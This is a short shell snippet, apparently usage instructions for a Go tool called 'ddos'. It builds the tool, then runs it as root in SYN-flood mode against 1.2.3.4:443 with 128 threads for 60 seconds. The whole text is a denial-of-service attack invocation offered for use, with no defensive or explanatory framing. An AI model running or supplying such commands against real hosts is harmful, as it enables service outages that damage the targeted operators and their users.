mkdir ddos-go && cd ddos-go   # save the files here
go mod tidy && go build -o ddos .
sudo ./ddos -mode syn -target 1.2.3.4:443 -threads 128 -duration 60s